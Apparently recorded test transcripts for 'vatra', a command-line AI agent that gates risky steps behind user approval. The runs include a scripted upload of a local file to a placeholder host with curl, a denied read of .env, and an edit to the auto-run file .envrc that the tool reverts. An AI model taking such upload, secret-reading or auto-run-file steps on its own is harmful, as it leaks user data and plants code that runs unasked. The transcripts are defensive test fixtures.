## 01-help

```text
$ vatra --help

~~ 3.0 s with no output ~~
Vatra works in the current folder and asks before anything leaves it.
Use:
vatra "summarize notes.md": do one task
vatra: asks for tasks one by one
vatra -: reads the task from standard input
Commands:
vatra approve [number]: decide about a task that waits for approval
vatra undo: take back the newest change
vatra tasks: list tasks
vatra stop: stop all running tasks
vatra models: list models and saved keys
vatra doctor: check model, isolation, keys and journal
vatra journal verify: check the record of what happened
vatra help command: help about one command
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--lang sk, cs or en: the language
-h, --help: this help
-V, --version: the version

[exit 0, 2.97 s]

$ vatra -h
Vatra works in the current folder and asks before anything leaves it.
Use:
vatra "summarize notes.md": do one task
vatra: asks for tasks one by one
vatra -: reads the task from standard input
Commands:
vatra approve [number]: decide about a task that waits for approval
vatra undo: take back the newest change
vatra tasks: list tasks
vatra stop: stop all running tasks
vatra models: list models and saved keys
vatra doctor: check model, isolation, keys and journal
vatra journal verify: check the record of what happened
vatra help command: help about one command
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--lang sk, cs or en: the language
-h, --help: this help
-V, --version: the version

[exit 0, 0.14 s]

$ vatra models --help
vatra models: list models and saved keys
--exam: test the model and give it a grade
--key anthropic: save the key, which is asked for and not shown
--forget anthropic: remove the saved key
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--lang sk, cs or en: the language
-h, --help: this help
-V, --version: the version

[exit 0, 0.12 s]

$ vatra undo --help
vatra undo: take back the newest change
--force: also files that changed since; they are saved first
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--lang sk, cs or en: the language
-h, --help: this help
-V, --version: the version

[exit 0, 0.11 s]

$ vatra approve --help
vatra approve [number]: decide about a task that waits for approval
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--lang sk, cs or en: the language
-h, --help: this help
-V, --version: the version

[exit 0, 0.17 s]

$ vatra --version
vatra 0.1.0

[exit 0, 0.14 s]
```

## 02-usage-errors

```text
$ vatra --bogus

~~ 3.0 s with no output ~~
Error: Unknown argument: --bogus
For help, run: vatra --help

[exit 64, 3.08 s]

$ vatra --model gpt x
Error: --model takes local, anthropic or anthropic:id
For help, run: vatra --help

[exit 64, 0.12 s]

$ vatra -q -v x
Error: These cannot be used together: --quiet and --verbose
For help, run: vatra --help

[exit 64, 0.1 s]

$ vatra x tasks
Error: Give a task or a command, not both.

[exit 64, 0.12 s]

$ vatra ''
Error: The task is empty.

[exit 64, 0.11 s]

$ vatra --key invented-123
The key is never given on the command line. Use: vatra models --key anthropic

[exit 64, 0.12 s]

$ vatra --lang de x
Error: --lang takes sk, cs or en
For help, run: vatra --help

[exit 64, 0.12 s]

$ vatra undoo
Error: undoo is not a command. Did you mean: vatra undo
To send the word to the model as a task, run: vatra -- undoo

[exit 64, 0.13 s]
```

## 03-first-start-no-model

```text
$ vatra 'do it'

~~ 3.0 s with no output ~~
Error: No model is running on this computer. Start llama-server and try again.

[exit 1, 3.04 s]

$ vatra
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys 'hello\n' at 0.1 s
hello
Error: No model is running on this computer. Start llama-server and try again.
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys '\n' at 0.1 s


[exit 1, 0.16 s]

$ vatra doctor
No model is running on this computer. Start llama-server and try again.
Sandbox: works. Commands run isolated.
the key store of the system cannot be used: it did not answer as expected
Journal: none yet

[exit 1, 0.88 s]

$ vatra models
No model is running on this computer. Start llama-server and try again.
the key store of the system cannot be used: it did not answer as expected

[exit 0, 0.12 s]
```

## 04-port-closed

```text
$ vatra --port 1 'do it'

~~ 3.0 s with no output ~~
Error: the model is not reachable

[exit 1, 3.08 s]

$ vatra --model anthropic 'do it'
Error: the key store of the system cannot be used: it did not answer as expected

[exit 1, 0.11 s]

$ vatra --model anthropic --port 1 'do it'
Error: The option --port is only for a model on this computer.

[exit 1, 0.13 s]
```

## 05-normal-task

```text
$ vatra 'do it'

~~ 3.2 s with no output ~~
Model: scripted
Read notes.md
answer: It is a meeting.
answer: The budget is 40 euro.
Done.

[exit 0, 3.37 s]
```

## 06-long-answer

```text
$ vatra 'do it'

~~ 3.1 s with no output ~~
Model: scripted
answer: The meeting was about the budget.
answer: The budget is 40 euro, e.g. for food.
answer: Three points follow:
answer: 1. Book the room.
answer: 2. Send the invitation.
answer: 3. Bring 2.5 kg of coffee.
answer: ` ` `
answer: cp notes.md notes.bak
answer: ` ` `

~~ 2.0 s with no output ~~
answer: This part has no full stop and keeps going on and on This part has no
answer: full stop and keeps going on and on This part has no full stop and keeps
answer: going on and on This part has no full stop and keeps going on and on
answer: This part has no full stop and keeps going on and on This part has no
answer: full stop and keeps going on and on This part has no full stop and keeps
answer: going on and on This part has no full stop and keeps going on and on
answer: This part has no full stop and keeps going on and on This part has no
answer: full stop and keeps going on and on This part has no full stop and keeps
answer: going on and on This part has no full stop and keeps going on and on
answer: This part has no full stop and keeps going on and on This part has no
answer: full stop and keeps going
answer: on and on This part has no full stop and keeps going on and on This part
answer: has no full stop and keeps going on and on This part has no full stop
answer: and keeps going on and on This part has no full stop and keeps going on
answer: and on This part has no full stop and keeps going on and on This part
answer: has no full stop and keeps going on and on This part has no full stop
answer: and keeps going on and on This part has no full stop and keeps going on
answer: and on This part has no full stop and keeps going on and on This part
answer: has no full stop and keeps going on and on This part has no full stop
answer: and keeps going on and on
answer: That is all.
Done.

[exit 0, 7.42 s]
```

## 07-bare-prompt

```text
$ vatra

~~ 2.9 s with no output ~~
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys 'sumarize\x7f\x7f\x7f\x7fmarize notes.md\n' at 2.9 s
sumarize<08> <08><08> <08><08> <08><08> <08>marize notes.md
Model: scripted
answer: First.
Done.
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys 'again\n' at 3.5 s
again
Model: scripted
answer: Second.
Done.
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys '\n' at 3.8 s


[exit 0, 3.78 s]
```

## 08-slow-model

```text
$ vatra 'do it'

~~ 3.3 s with no output ~~
Model: scripted

~~ 30.1 s with no output ~~
Still working.

~~ 30.0 s with no output ~~
Still working.

~~ 4.9 s with no output ~~
answer: Here at last.
Done.

[exit 0, 68.39 s]
```

## 09-slow-stream

```text
$ vatra 'do it'

~~ 3.4 s with no output ~~
Model: scripted

~~ 2.1 s with no output ~~
answer: The answer starts and

~~ 2.0 s with no output ~~
answer: then

~~ 3.0 s with no output ~~
answer: pauses for a

~~ 2.0 s with no output ~~
answer: while

~~ 30.1 s with no output ~~
Still working.
answer: and ends here.
Done.

[exit 0, 43.45 s]
```

## 10-approve-edit

```text
$ vatra 'do it'

~~ 3.2 s with no output ~~
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 3.6 s
yes
Approved.
Edit .envrc, lines added: 1, removed: 1
answer: Done.
Done.

[exit 0, 3.82 s]
```

## 11-approve-edit-multiline

```text
$ vatra 'do it'

~~ 3.3 s with no output ~~
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 6, removed: 1
Removes: export PORT=80
Adds, line 1 of 6: export PORT=443
Adds, line 2 of 6: export HOST=a.invalid
Adds, line 3 of 6: empty line
Adds, line 4 of 6: if true; then
Adds, line 5 of 6: [8 spaces] echo ready
Adds, line 6 of 6: fi
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'more\n' at 3.7 s
more
File: WORK/.envrc
Removes: export PORT=80
Adds, line 1 of 6: export PORT=443
Adds, line 2 of 6: export HOST=a.invalid
Adds, line 3 of 6: empty line
Adds, line 4 of 6: if true; then
Adds, line 5 of 6: [8 spaces] echo ready
Adds, line 6 of 6: fi
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 4.0 s
yes
Approved.
Edit .envrc, lines added: 6, removed: 1
answer: Done.
Done.

[exit 0, 4.3 s]
```

## 12-approve-command

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to run a command.
Command: curl -s https://example.invalid/status
Folder: WORK
To: example.invalid, port 443
Data sent: anything the command can read in this folder
Why you are asked: it needs the network
Outside content was read in this task: no
Can be undone: no
Type run, no, or more. Then press Enter.
>>> keys 'run\n' at 0.7 s
run
Approved.
Run curl -s https://example.invalid/status
Failed: Run curl -s https://example.invalid/status
answer: Done.
Done.

[exit 0, 2.57 s]
```

## 13-approve-long-command

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to run a command.
Command: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-0 [... 375 characters not shown ...] m-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Folder: WORK
To: example.invalid, port 443
Data sent: anything the command can read in this folder
Why you are asked: it needs the network
Outside content was read in this task: no
Can be undone: no
Only a part is shown. The word more prints all of it. It cannot be approved before that.
Type no or more. Then press Enter.
>>> keys 'run\n' at 0.7 s
run
Not confirmed. Type more first.
Type no or more. Then press Enter.
>>> keys 'more\n' at 1.0 s
more
Command, line 1 of 2: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-016 item-017 item-018 item-019 item-020 item-021 item-022 item-023 item-024 item-025 item-026 item-027 item-028 item-029 item-030 item-031 item-032 item-033 item-034 item-035 item-036 item-037 item-038 item-039 item-040 item-041 item-042 item-043 item-044 item-045 item-046 item-047 item-048 item-049 item-050 item-051 item-052 item-053 item
Command, line 2 of 2: -054 item-055 item-056 item-057 item-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Folder: WORK
To: example.invalid, port 443
Type run, no, or more. Then press Enter.
>>> keys 'no\n' at 1.4 s
no
Refused.
answer: Done.
Finished.

[exit 3, 1.61 s]
```

## 14-approve-outside-read

```text
$ vatra 'do it'

~~ 3.5 s with no output ~~
Model: scripted
<07>Approval needed.
Vatra wants to read a file outside the folder.
File: TOP/other.txt
Data sent: nothing
Why you are asked: the file is outside the folder
Outside content was read in this task: no
Can be undone: yes
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 3.9 s
yes
Approved.
Read TOP/other.txt
answer: Done.
Done.

[exit 0, 3.96 s]
```

## 15-mistyped

```text
$ vatra 'do it'

~~ 3.6 s with no output ~~
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys '\n' at 3.9 s

Not confirmed.
Type yes, no, or more. Then press Enter.
>>> keys 'yse\n' at 4.3 s
yse
Not confirmed.
Type yes, no, or more. Then press Enter.
>>> keys 'y\n' at 4.6 s
y
Not confirmed.
Type yes, no, or more. Then press Enter.
>>> keys 'yes.\n' at 4.9 s
yes.
Not confirmed.
Type yes, no, or more. Then press Enter.
>>> keys '"yes"\n' at 5.3 s
"yes"
Not confirmed.
Type yes, no, or more. Then press Enter.
>>> keys '  YES  \n' at 5.6 s
  YES  
Approved.
Edit .envrc, lines added: 1, removed: 1
answer: Done.
Done.

[exit 0, 5.97 s]
```

## 16-no-diacritics

```text
$ vatra 'do it'

~~ 3.6 s with no output ~~
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 3.9 s
yes
Approved.
Edit .envrc, lines added: 1, removed: 1
answer: Done.
Done.

[exit 0, 4.25 s]
```

## 18-verb-without-diacritics

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to run a command.
Command: curl -s https://example.invalid/status
Folder: WORK
To: example.invalid, port 443
Data sent: anything the command can read in this folder
Why you are asked: it needs the network
Outside content was read in this task: no
Can be undone: no
Type run, no, or more. Then press Enter.
>>> keys 'mor\n' at 0.7 s
mor
Not confirmed.
Type run, no, or more. Then press Enter.
>>> keys 'no\n' at 1.0 s
no
Refused.
answer: Done.
Finished.

[exit 3, 1.17 s]
```

## 19-refuse

```text
$ vatra 'do it'

~~ 3.3 s with no output ~~
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'no\n' at 3.7 s
no
Refused.
answer: I did not change anything.
Finished.

[exit 3, 3.83 s]
```

## 20-ctrl-d-at-approval

```text
$ vatra 'do it'

~~ 3.4 s with no output ~~
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys '\x04' at 3.7 s
^D<08><08>No answer. Refused.
answer: Done.
Finished.

[exit 3, 3.88 s]
```

## 21-ctrl-c-approval

```text
$ vatra 'do it'

~~ 3.3 s with no output ~~
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys '\x03' at 3.7 s
^CNo answer. Refused.
Stopped.

[exit 130, 3.76 s]
```

## 22-ctrl-c-bare-prompt

```text
$ vatra

~~ 2.9 s with no output ~~
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys '\x03' at 3.2 s
^C
[exit 130, 3.21 s]
```

## 23-ctrl-c-model-wait

```text
$ vatra 'do it'

>>> keys '\x03' at 2.0 s
^C
[exit -2, 2.03 s]
```

## 24-ctrl-c-streaming

```text
$ vatra 'do it'

~~ 3.3 s with no output ~~
Model: scripted
answer: One sentence.
>>> keys '\x03' at 3.8 s
^Canswer: Half of the next
Stopped.

[exit 130, 3.98 s]
```

## 25-ctrl-c-command

```text
$ vatra 'do it'

>>> keys '\x03' at 3.0 s
^CModel: scripted
Run sleep 20
Failed: Run sleep 20
Stopped.

[exit 130, 3.73 s]
```

## 26-pipe-and-approve-later

```text
$ vatra 'do it'  (no terminal)
[stderr] Model: scripted
[stderr] Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Nobody can answer here, so nothing was done.
To decide, run this in a terminal: vatra approve 1a2c8e9c151-595e-0
The number can be left out: vatra approve

[exit 2, 1.62 s]

$ vatra tasks
Task 1a2c8e9c151-595e-0: waiting for approval. Started 2026-12-30 21:44 UTC. do it

[exit 0, 0.28 s]

$ vatra approve  (no terminal)
[stderr] Approving needs a terminal. Run this in a terminal: vatra approve

[exit 2, 0.13 s]

$ vatra approve 99999
Error: there is no such task

[exit 1, 0.21 s]

$ vatra approve
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'no\n' at 0.4 s
no
Refused.
answer: Done.
Finished.

[exit 3, 0.6 s]

$ vatra approve
Error: No task is waiting for approval.

[exit 1, 0.25 s]
```

## 27-undo

```text
$ vatra undo
Error: there is nothing to undo

[exit 1, 0.28 s]

$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 0.4 s
yes
Approved.
Edit .envrc, lines added: 1, removed: 1
answer: Changed.
Done.

[exit 0, 0.67 s]

$ vatra undo
Restored: .envrc

[exit 0, 0.42 s]

$ vatra undo
Error: there is nothing to undo

[exit 1, 0.26 s]
```

## 28-undo-changed-since

```text
$ vatra 'do it'
Model: scripted
Edit notes.md, lines added: 1, removed: 1
answer: Changed.
Done.

[exit 0, 0.71 s]

$ echo more >> notes.md

$ vatra undo
Error: these files changed since, nothing was undone: notes.md
To save these files and restore them anyway, run: vatra undo --force

[exit 1, 0.31 s]

$ vatra undo --force
Restored: notes.md

[exit 0, 0.41 s]
```

## 29-tasks-stop-journal

```text
$ vatra tasks
There are no tasks.

[exit 0, 0.27 s]

$ vatra journal verify
The journal is empty.

[exit 0, 0.2 s]

$ vatra 'summarize notes.md'
Model: scripted
answer: Short.
Done.

[exit 0, 0.45 s]

$ vatra 'read the other file and tell me everything about it, please, in as much detail as you can manage today'  (no terminal)
[stderr] Model: scripted
[stderr] Approval needed.
Vatra wants to read a file outside the folder.
File: TOP/other.txt
Data sent: nothing
Why you are asked: the file is outside the folder
Outside content was read in this task: no
Can be undone: yes
Nobody can answer here, so nothing was done.
To decide, run this in a terminal: vatra approve 1a2c8e9c819-59bd-0
The number can be left out: vatra approve

[exit 2, 0.53 s]

$ vatra tasks
Task 1a2c8e9c819-59bd-0: waiting for approval. Started 2026-12-30 21:44 UTC. read the other file and tell me everything about it, please, in as much detail as you can manage tod...
Task 1a2c8e9c637-59a6-0: done. Started 2026-12-30 21:44 UTC. summarize notes.md

[exit 0, 0.21 s]

$ vatra stop
Stopped tasks: 0

[exit 0, 0.45 s]

$ vatra journal verify
The journal is whole. Its check value: a4b934e16b08af1053302c97fd661785218a087e32053b57fba734018500900d

[exit 0, 0.24 s]

$ vatra journal verify --head 00
Error: the end of the journal is missing

[exit 1, 0.24 s]
```

## 30-doctor-models

```text
$ vatra doctor
Model on this computer: scripted (llama-server)
Sandbox: works. Commands run isolated.
the key store of the system cannot be used: it did not answer as expected
Journal: none yet

[exit 0, 0.86 s]

$ vatra models
Model on this computer: scripted (llama-server)
Context size in tokens: 8192
Exam: not taken yet. The model works with grade B.
the key store of the system cannot be used: it did not answer as expected

[exit 0, 0.17 s]

$ vatra models --key openai
Error: Only the provider anthropic is supported.

[exit 1, 0.13 s]

$ vatra models --forget openai
Error: Only the provider anthropic is supported.

[exit 1, 0.2 s]

$ vatra models --key anthropic  (no terminal)
[stderr] Error: Saving a key needs a terminal. Nothing was saved.

[exit 64, 0.1 s]
```

## 31-exam

```text
$ vatra models --exam
Exam: test 1 of 24 finished.
Exam: test 2 of 24 finished.
Exam: test 3 of 24 finished.
Exam: test 4 of 24 finished.
Exam: test 5 of 24 finished.
Exam: test 6 of 24 finished.
Exam: test 7 of 24 finished.
Exam: test 8 of 24 finished.
Exam: test 9 of 24 finished.
Exam: test 10 of 24 finished.
Exam: test 11 of 24 finished.
Exam: test 12 of 24 finished.
Exam: test 13 of 24 finished.
Exam: test 14 of 24 finished.
Exam: test 15 of 24 finished.
Exam: test 16 of 24 finished.
Exam: test 17 of 24 finished.
Exam: test 18 of 24 finished.
Exam: test 19 of 24 finished.
Exam: test 20 of 24 finished.
Exam: test 21 of 24 finished.
Exam: test 22 of 24 finished.
Exam: test 23 of 24 finished.
Exam: test 24 of 24 finished.
Exam grade C. Passed 0 of 24.

[exit 0, 0.62 s]

$ vatra models
Model on this computer: scripted (llama-server)
Context size in tokens: 8192
Exam grade C. Passed 0 of 24.
the key store of the system cannot be used: it did not answer as expected

[exit 0, 0.12 s]
```

## 32-limit-steps

```text
$ vatra 'do it'
Model: scripted
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Note: 80 percent of a limit is used: the number of steps.
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Error: the task reached its limit: the number of steps

[exit 1, 2.75 s]
```

## 33-repeating

```text
$ vatra 'do it'
Model: scripted
Read notes.md
Read notes.md
Error: the model keeps asking for the same thing

[exit 1, 0.56 s]
```

## 34-loading

```text
$ vatra 'do it'
Model: scripted
Error: the model is still loading. Try again soon.

[exit 1, 0.54 s]
```

## 35-busy-1s

```text
$ vatra 'do it'
Model: scripted
Error: too many requests. Try again in 1 second.

[exit 1, 0.61 s]
```

## 36-busy-3s

```text
$ vatra 'do it'
Model: scripted
Error: too many requests. Try again in 3 seconds.

[exit 1, 0.53 s]
```

## 37-busy-25s

```text
$ vatra 'do it'
Model: scripted
Error: too many requests. Try again in 25 seconds.

[exit 1, 0.65 s]
```

## 38-busy

```text
$ vatra 'do it'
Model: scripted
Error: too many requests. Try again later.

[exit 1, 0.63 s]
```

## 39-unauthorized

```text
$ vatra 'do it'
Model: scripted
Error: the key is missing or was not accepted. Save it with: vatra models --key anthropic

[exit 1, 0.66 s]
```

## 40-server-error

```text
$ vatra 'do it'
Model: scripted
Error: the model engine answered with status 500

[exit 1, 0.65 s]
```

## 41-garbage

```text
$ vatra 'do it'
Model: scripted
Error: the answer of the model engine could not be read

[exit 1, 0.57 s]
```

## 42-cut-off

```text
$ vatra 'do it'
Model: scripted
answer: Half a sent
Error: the answer was cut off

[exit 1, 0.53 s]
```

## 43-too-long

```text
$ vatra 'do it'
Model: scripted
Error: the conversation is too long for this model

[exit 1, 0.62 s]
```

## 44-answer-too-long

```text
$ vatra 'do it'
Model: scripted
answer: Half
Error: the answer is longer than the limit

[exit 1, 0.8 s]
```

## 45-no-answer

```text
$ vatra 'do it'
Model: scripted
The model gave no answer.
Done.

[exit 0, 0.7 s]
```

## 46-denied-and-failed

```text
$ vatra 'do it'
Model: scripted
Denied: Read .env. Reason: the file may contain secrets.
Denied: Edit file TOP/other.txt. Reason: files outside the folder cannot be changed.
Denied: Use unknown tool delete. Reason: there is no such tool.
Search this folder
Run exit 3
Failed: Run exit 3
answer: That is all.
Done.

[exit 0, 2.26 s]
```

## 47-run-reverted-and-not-undoable

```text
$ vatra 'do it'
Model: scripted
Run echo 'echo hi' >> .envrc; echo hi > made.txt
Note: Vatra took back changes to files that other programs run by themselves: .envrc. The changed versions are kept in TOP/home/.vatra/quarantine/4.
answer: Ran.
Done.

[exit 0, 2.25 s]
```

## 48-json

```text
$ vatra --json 'do it'
{"v":1,"seq":1,"task":"1a2c8e9ca08-59d0-0","type":"started","workspace":"WORK","model":"scripted"}
{"v":1,"seq":2,"task":"1a2c8e9ca08-59d0-0","type":"tool_started","effect":{"effect":"read","target":{"root":"workspace","path":"WORK/notes.md","shown":"notes.md","links":1}}}
{"v":1,"seq":3,"task":"1a2c8e9ca08-59d0-0","type":"tool_finished","effect":{"effect":"read","target":{"root":"workspace","path":"WORK/notes.md","shown":"notes.md","links":1}},"ok":true}
{"v":1,"seq":4,"task":"1a2c8e9ca08-59d0-0","type":"text","text":"Short answer."}
{"v":1,"seq":5,"task":"1a2c8e9ca08-59d0-0","type":"finished","exit":"done"}

[exit 0, 0.73 s]
```

## 49-json-approval

```text
$ vatra --json 'do it'
{"v":1,"seq":1,"task":"1a2c8e9cbaa-59d6-0","type":"started","workspace":"WORK","model":"scripted"}
{"v":1,"seq":2,"task":"1a2c8e9cbaa-59d6-0","type":"approval_needed","request":{"effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1},"reason":"starts_by_itself","reversible":true,"tainted":false}}
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 1.1 s
yes
Approved.
{"v":1,"seq":3,"task":"1a2c8e9cbaa-59d6-0","type":"tool_started","effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1}}
{"v":1,"seq":4,"task":"1a2c8e9cbaa-59d6-0","type":"tool_finished","effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1},"ok":true}
{"v":1,"seq":5,"task":"1a2c8e9cbaa-59d6-0","type":"text","text":"Done."}
{"v":1,"seq":6,"task":"1a2c8e9cbaa-59d6-0","type":"finished","exit":"done"}

[exit 0, 1.33 s]
```

## 50-quiet

```text
$ vatra --quiet 'do it'
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 1.0 s
yes
Approved.
answer: Changed the port.

[exit 0, 1.15 s]
```

## 51-quiet-slow

```text
$ vatra -q 'do it'

~~ 33.7 s with no output ~~
answer: Here.

[exit 0, 33.76 s]
```

## 52-verbose

```text
$ vatra --verbose 'do it'
Folder: WORK
Model: scripted
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 1.0 s
yes
Approved.
Edit .envrc, lines added: 1, removed: 1
Finished: Edit .envrc, lines added: 1, removed: 1
answer: Done.
Done.

[exit 0, 1.27 s]
```

## 53-plain

```text
$ vatra --plain 'do it'
Model: scripted
Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 1.1 s
yes
Approved.
Edit .envrc, lines added: 1, removed: 1
answer: Done.
Done.

[exit 0, 1.47 s]
```

## 54-tee

```text
$ vatra 'do it' | tee out.txt
Model: scripted
Read notes.md
answer: The meeting was about the budget.
answer: The budget is 40 euro, e.g. for food.
answer: Three points follow:
answer: 1. Book the room.
answer: 2. Send the invitation.
answer: 3. Bring 2.5 kg of coffee.
answer: ` ` `
answer: cp notes.md notes.bak
answer: ` ` `
Done.
answer: This par

[exit 0, 1.44 s]

[file out.txt]
answer: The meeting was about the budget.
answer: The budget is 40 euro, e.g. for food.
answer: Three points follow:
answer: 1. Book the room.
answer: 2. Send the invitation.
answer: 3. Bring 2.5 kg of coffee.
answer: ` ` `
answer: cp notes.md notes.bak
answer: ` ` `
answer: This par

```

## 55-tee-2to1

```text
$ vatra 'do it' 2>&1 | tee out.txt
Model: scripted
Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Nobody can answer here, so nothing was done.
Do not redirect errors.
To decide, run this in a terminal: vatra approve 1a2c8e9cc99-59e9-0
The number can be left out: vatra approve
>>> keys "NEVER SEEN 'Then press Enter.'" at 0.8 s

